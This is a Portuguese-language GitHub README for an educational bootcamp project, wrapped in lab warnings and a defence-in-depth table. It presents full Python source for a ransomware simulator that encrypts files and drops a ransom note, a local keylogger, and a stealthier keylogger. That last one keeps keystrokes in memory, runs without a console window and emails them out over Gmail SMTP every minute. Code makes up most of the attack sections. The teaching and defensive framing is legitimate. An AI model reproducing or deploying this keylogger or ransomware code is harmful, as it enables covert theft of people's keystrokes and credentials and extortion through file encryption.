# 🛡️ Simulação de Malwares com Python e Estratégias de Defesa Cibernética

![Python](https://img.shields.io/badge/Python-3.10+-3776AB?style=for-the-badge&logo=python&logoColor=white)
![Security](https://img.shields.io/badge/Cybersecurity- Ambiente_Controlado-critical?style=for-the-badge)
![DIO](https://img.shields.io/badge/DIO-Desafio_de_Projeto-blue?style=for-the-badge)

Repositório desenvolvido como entrega prática do desafio de Cibersegurança da **Digital Innovation One (DIO)**. O objetivo deste projeto é compreender, implementar e documentar — em um **ambiente 100% isolado e controlado** — o funcionamento básico de duas ameaças recorrentes no cenário cibernético: **Ransomware** e **Keylogger**, utilizando a linguagem **Python**, além de analisar medidas práticas de **detecção, mitigação e prevenção (Blue Team)**.

> ⚠️ **Aviso Ético e Legal:** Todo o código e documentação presentes neste repositório possuem finalidade **estritamente educacional e acadêmica**. Os experimentos foram desenhados para operar apenas sobre diretórios locais de teste em máquinas virtuais isoladas (sandbox). Utilizar técnicas de captura de dados ou criptografia não autorizada contra sistemas de terceiros é crime previsto em lei.

---

## 📌 Sumário

1. [Objetivos de Aprendizagem](#1-objetivos-de-aprendizagem)
2. [Ambiente de Testes e Segurança](#2-ambiente-de-testes-e-segurança)
3. [Simulação de Ransomware em Python](#3-simulação-de-ransomware-em-python)
4. [Simulação de Keylogger em Python](#4-simulação-de-keylogger-em-python)
5. [Estratégias de Defesa e Mitigação](#5-estratégias-de-defesa-e-mitigação)
6. [Estrutura do Repositório](#6-estrutura-do-repositório)
7. [Como Executar no Laboratório](#7-como-executar-no-laboratório)
8. [Referências e Documentações](#8-referências-e-documentações)

---

## 1. Objetivos de Aprendizagem

- Compreender na prática a mecânica de funcionamento de um **Ransomware** (sequestro lógico de dados via criptografia) e de um **Keylogger** (captura furtiva de entradas de teclado e exfiltração).
- Identificar como malwares exploram tanto vulnerabilidades técnicas quanto o fator humano (engenharia social e phishing).
- Desenvolver scripts simples em **Python** utilizando bibliotecas como `cryptography` (Fernet), `pynput`, `smtplib` e `threading`.
- Refletir sobre arquitetura defensiva em camadas: **Antivírus/EDR, Firewall, Sandboxing, Política de Backups e Conscientização do Usuário**.

---

## 2. Ambiente de Testes e Segurança

Para garantir total segurança durante os estudos, os testes devem ser conduzidos dentro de uma **Máquina Virtual (VM)** isolada do sistema hospedeiro, com *snapshots* previamente configurados para restauração imediata.

```mermaid
flowchart LR
    subgraph Sandbox["Máquina Virtual Isolada (Sandbox)"]
        Ransom["Script Ransomware"] -->|"Criptografa / Descriptografa"| TestDir["Pasta ./test_files"]
        Ransom -->|"Gera"| Note["LEIA_ISSO.txt + chave.key"]
        Keylog["Script Keylogger"] -->|"Captura eventos"| Buffer["log.txt / Buffer em Memória"]
    end
    Buffer -.->|"Exfiltração Simulada (SMTP TLS)"| Mail["Conta de E-mail de Teste"]
```

**Boas práticas adotadas nos scripts:**
- O simulador de Ransomware atua **exclusivamente** dentro do subdiretório `./test_files`, ignorando arquivos `.py` e `.key`.
- O simulador de Keylogger possui condição explícita de parada e utiliza credenciais apenas de contas descartáveis de laboratório (ou variáveis de ambiente).

---

## 3. Simulação de Ransomware em Python

### Como funciona?
Um **Ransomware** moderno sequestra a disponibilidade dos dados da vítima ao criptografar arquivos locais ou de rede e exigir um pagamento em troca da chave de descriptografia. Nesta simulação educacional, utilizamos a criptografia simétrica **Fernet** (baseada em **AES-128 em modo CBC** com autenticação **HMAC-SHA256**) da biblioteca `cryptography`.

### Etapas Implementadas
1. **Criação de arquivos de teste:** arquivos fictícios (`dados_confidenciais.txt`, `senhas.txt`) dentro da pasta `test_files/`.
2. **Geração da chave (`chave.key`):** criação da chave simétrica necessária para cifrar e decifrar os dados.
3. **Criptografia (`ransomware.py`):** varredura controlada da pasta `test_files/`, sobrescrevendo o conteúdo original pelo conteúdo cifrado e gerando o aviso `LEIA_ISSO.txt`.
4. **Recuperação (`descriptografar.py`):** leitura da chave `chave.key` e reversão dos arquivos ao estado original.

### Código: `ransomware.py`

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar (restrito à pasta de teste)
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem simulada de resgate
def criar_mensagem_resgate():
    with open("LEIA_ISSO.txt", "w", encoding="utf-8") as f:
        f.write("ATENÇÃO: Seus arquivos de teste foram criptografados!\n")
        f.write("Esta é uma simulação educacional do Bootcamp DIO.\n")
        f.write("Execute o script descriptografar.py com a chave.key para restaurá-los.\n")

# 6. Execução principal
def main():
    os.makedirs("test_files", exist_ok=True)
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Simulação concluída: arquivos em 'test_files/' criptografados!")

if __name__ == "__main__":
    main()
```

### Código: `descriptografar.py`

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("Arquivos restaurados com sucesso!")

if __name__ == "__main__":
    main()
```

---

## 4. Simulação de Keylogger em Python

### Como funciona?
Um **Keylogger** é um spyware projetado para monitorar e registrar silenciosamente as teclas pressionadas pelo usuário, visando capturar credenciais, mensagens e informações sensíveis. Com a biblioteca `pynput`, é possível escutar eventos globais de teclado do sistema operacional.

### Versão 1 — Captura Local em Arquivo (`keylogger.py`)
Registra os caracteres digitados em um arquivo `log.txt`, tratando teclas especiais (`Espaço`, `Enter`, `Tab`, `Backspace`) e ignorando teclas modificadoras isoladas (`Shift`, `Ctrl`, `Alt`).

```python
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" [BACKSPACE] ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
                return False  # Encerra o listener ao pressionar ESC no laboratório
            elif key in IGNORAR:
                pass
            else:
                f.write(f" [{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

### Versão 2 — Furtividade e Envio Automático por E-mail (`keylogger_email.py`)
Para demonstrar como atacantes evitam deixar rastros em disco e exfiltram os dados capturados:
- **Redução de artefatos locais:** em vez de gravar continuamente um arquivo `.txt` visível no disco, os caracteres ficam armazenados temporariamente em uma variável em memória (`log`).
- **Execução sem janela de terminal:** no Windows, scripts salvos com extensão `.pyw` (executados via `pythonw.exe`) rodam em segundo plano sem abrir janela de console.
- **Exfiltração periódica:** utiliza `threading.Timer` aliado ao módulo `smtplib` para despachar o conteúdo acumulado a cada intervalo definido via protocolo SMTP com criptografia TLS.

```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer
import os

log = ""

# Configurações de e-mail de laboratório (utilize variáveis de ambiente e Senha de App)
EMAIL_ORIGEM = os.getenv("LAB_EMAIL_ORIGEM", "seu_email_teste@gmail.com")
EMAIL_DESTINO = os.getenv("LAB_EMAIL_DESTINO", "seu_email_teste@gmail.com")
SENHA_EMAIL = os.getenv("LAB_SENHA_APP", "sua_senha_de_app_aqui")

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg["Subject"] = "Dados capturados pelo Keylogger (Simulação DIO)"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro no envio:", e)

        log = ""

    # Agenda o próximo envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
```

---

## 5. Estratégias de Defesa e Mitigação

Compreender a mecânica ofensiva evidencia por que a segurança cibernética moderna depende de **Defesa em Profundidade (Defense in Depth)**. Abaixo estão os principais pilares para prevenir, detectar e responder a Ransomwares e Keyloggers:

| Camada de Defesa | Como Atua Contra Ransomware | Como Atua Contra Keylogger |
| :--- | :--- | :--- |
| **Antivírus / EDR** | Detecta assinaturas conhecidas e bloqueia comportamentos anômalos, como alteração/criptografia em massa de arquivos (*canary files*). | Identifica processos suspeitos registrando *hooks* globais de teclado (ex.: APIs de captura de eventos) em segundo plano. |
| **Firewall e Rede** | Bloqueia comunicação com servidores de Comando e Controle (C2) e movimentação lateral (SMB/RDP). | Restringe tráfego de saída não autorizado (egress filtering) em portas como SMTP (`25`, `465`, `587`), impedindo a exfiltração. |
| **Sandboxing** | Executa anexos e binários desconhecidos em ambiente virtual isolado antes de permitir sua abertura na máquina real. | Revela tentativas ocultas de persistência, leitura de teclado e conexões externas durante a análise dinâmica. |
| **Backups e MFA** | Estratégia **3-2-1** com backups offline/imutáveis garante restauração sem pagamento de resgate. | **Autenticação Multifator (MFA)** e gerenciadores de senhas neutralizam o uso de credenciais capturadas via teclado. |
| **Fator Humano** | Treinamento contra *phishing*, anexos com dupla extensão (`.pdf.exe`) e macros maliciosas evita a infecção inicial. | Verificação de remetentes, downloads apenas de fontes oficiais e não execução de scripts desconhecidos. |

### Boas Práticas Essenciais de Prevenção
1. **Regra de Backup 3-2-1:** manter ao menos **3** cópias dos dados, em **2** mídias diferentes, sendo **1** fora do local e isolada da rede (*air-gapped* / imutável).
2. **Princípio do Menor Privilégio (PoLP):** usuários comuns não devem operar com permissões de Administrador, limitando o alcance de qualquer script malicioso.
3. **Atualizações Constantes (Patch Management):** manter sistema operacional, interpretadores e softwares atualizados corrige vulnerabilidades exploradas por *droppers*.
4. **Conscientização Contínua:** a maior parte das infecções começa por **Engenharia Social**. Simulações internas de phishing e cultura de verificação reduzem drasticamente a superfície de ataque.

---

## 6. Estrutura do Repositório

```text
📦 simulacao-malwares-python-dio
 ┣ 📂 ransomware
 ┃ ┣ 📂 test_files
 ┃ ┃ ┣ 📜 dados_confidenciais.txt
 ┃ ┃ ┗ 📜 senhas.txt
 ┃ ┣ 📜 ransomware.py
 ┃ ┗ 📜 descriptografar.py
 ┣ 📂 keylogger
 ┃ ┣ 📜 keylogger.py
 ┃ ┗ 📜 keylogger_email.py
 ┣ 📂 images
 ┃ ┗ 📜 (capturas de tela opcionais dos testes em VM)
 ┣ 📜 requirements.txt
 ┗ 📜 README.md
```

---

## 7. Como Executar no Laboratório

> **Importante:** Execute apenas dentro de uma Máquina Virtual de estudos.

1. **Clone o repositório:**
   ```bash
   git clone https://github.com/SEU-USUARIO/NOME-DO-REPOSITORIO.git
   cd NOME-DO-REPOSITORIO
   ```

2. **Crie um ambiente virtual e instale as dependências:**
   ```bash
   python -m venv venv
   # Windows:
   venv\Scripts\activate
   # Linux/macOS:
   source venv/bin/activate

   pip install cryptography pynput
   ```

3. **Testando o Ransomware Simulado:**
   ```bash
   cd ransomware
   mkdir test_files
   echo "Dados de teste para laboratório" > test_files/dados_confidenciais.txt
   python ransomware.py
   # Verifique o arquivo criptografado e o LEIA_ISSO.txt, depois restaure:
   python descriptografar.py
   ```

4. **Testando o Keylogger Simulado (Local):**
   ```bash
   cd ../keylogger
   python keylogger.py
   # Digite algumas palavras de teste e pressione ESC para encerrar e conferir o log.txt
   ```

---

## 8. Referências e Documentações

- [Documentação Oficial do Python 3](https://docs.python.org/3/)
- [Cryptography — Fernet (Symmetric Encryption)](https://cryptography.io/en/latest/fernet/)
- [pynput — Monitoramento e Controle de Dispositivos de Entrada](https://pypi.org/project/pynput/)
- [smtplib — Cliente de Protocolo SMTP em Python](https://docs.python.org/3/library/smtplib.html)
- [CISA — StopRansomware Guide](https://www.cisa.gov/stopransomware)
- [Digital Innovation One (DIO)](https://www.dio.me/)
